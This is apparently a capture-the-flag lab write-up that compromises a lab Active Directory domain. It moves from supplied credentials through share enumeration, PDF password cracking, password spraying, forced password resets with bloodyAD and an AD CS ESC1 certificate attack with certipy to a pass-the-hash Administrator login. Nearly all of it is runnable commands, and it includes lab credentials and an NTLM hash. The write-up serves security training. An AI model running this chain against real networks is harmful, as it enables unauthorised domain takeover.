### Objective / Scope

You are a member of the Hack Smarter Red Team. During a phishing engagement, you were able to retrieve credentials for the client's Active Directory environment. Use these credentials to enumerate the environment, elevate your privileges, and demonstrate impact for the client.
### Starting Credentials

```
e.hills:Il0vemyj0b2025!
```
### Take Action

Firstly, perform nmap scan for ports opening

```sh
nmap -sC -sV -oN nmap_output 10.0.25.73 -Pn
```

![](Screenshot%202026-12-16%20at%2022.48.10.png)

Our domain is `WELCOME.local` let's add into /etc/hosts

```sh
sudo nano /etc/hosts

10.0.25.73 WELCOME.local DC01.WELCOME.local
```

```sh
nxc smb 10.0.25.73 -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

![](Screenshot%202026-12-16%20at%2022.51.38.png)

```bash
smbclient '//WELCOME.local/Human Resources' -U e.hills%'Il0vemyj0b2025!'
```

![](Screenshot%202026-12-16%20at%2022.58.30.png)

Only this file can be opened, I think it contain creds inside, but I need password to open it too ;) 

![](Screenshot%202026-12-16%20at%2023.00.10.png)

```sh
pdf2john '/home/sjke/HackSmarter/Welcome/Welcome Start Guide.pdf' > pdf.hash

john pdf.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

![](Screenshot%202026-12-16%20at%2023.05.58.png)

![](Screenshot%202026-12-16%20at%2023.06.29.png)

```sh
nxc smb 10.0.25.73 -u 'e.hills' -p 'Il0vemyj0b2025!' --rid-brute > users.txt

grep "SidTypeUser" users.txt | awk -F'\\' '{print $2}' | awk '{print $1}'
```

![](Screenshot%202026-12-16%20at%2023.12.17.png)

```sh
nxc smb 10.0.25.73 -u users.txt -p 'Welcome2025!@' --shares
```

![](Screenshot%202026-12-16%20at%2023.13.39.png)

User a.harris can change password of user i.park

![](Welcome-20261216-231424.png)

```sh
evil-winrm -i WELCOME.local -u a.harris -p 'Welcome2025!@'
```

![](Screenshot%202026-12-16%20at%2023.15.55.png)

```sh
bloodyAD --host '10.0.25.73' -d 'WELCOME.local' -u 'a.harris' -p 'Welcome2025!@' set password 'i.park' 'P@ssW0rd123'
```

![](Screenshot%202026-12-16%20at%2023.21.17.png)

ForceChangePassword on `svc_ca` via the `Helpdesk` group which `i.park` is part of

![](Welcome-20261216-232208.png)

```sh
bloodyAD --host '10.0.25.73' -d 'WELCOME.local' -u 'i.park' -p 'Pwned123!@' set password 'svc_ca' 'P@ssW0rd123'
```

AD CS (Active Directory Certificate Services) 

```sh
certipy find -u svc_ca@WELCOME.local -p 'P@ssW0rd123' -dc-ip 10.0.25.73 -vulnerable
```

![](Screenshot%202026-12-16%20at%2023.26.45.png)![](Screenshot%202026-12-16%20at%2023.26.53.png)

```sh
certipy req -u 'svc_ca' -p 'P@ssW0rd123' \
-ca 'WELCOME-CA' \
-template 'Welcome-Template' \
-upn 'administrator@WELCOME.local' \
-dc-ip 10.0.25.73 \
-target DC01.WELCOME.local
```

**Attack Overview (ESC1):**

- The `svc_ca` account holds enrollment rights for the `Welcome-Template` certificate template.
    
- This template is misconfigured with the `ENROLLEE_SUPPLIES_SUBJECT` flag enabled and manager approval disabled, allowing requesters to arbitrarily specify a Subject Alternative Name (SAN).
    
- Consequently, despite only having `svc_ca` privileges, an attacker can request a certificate specifying `administrator@WELCOME.local` as the SAN.
    
- AD CS signs and issues the certificate without verifying identity ownership → yielding a valid certificate with `UPN = Administrator` for privilege escalation/impersonation.

```sh
sudo ntpdate 10.0.25.73


certipy auth -pfx administrator.pfx -dc-ip 10.0.25.73
```

![](Screenshot%202026-12-16%20at%2023.30.33.png)

```sh
evil-winrm -u Administrator -H 0cf1b799460a39c852068b7c0574677a -i 10.0.25.73
```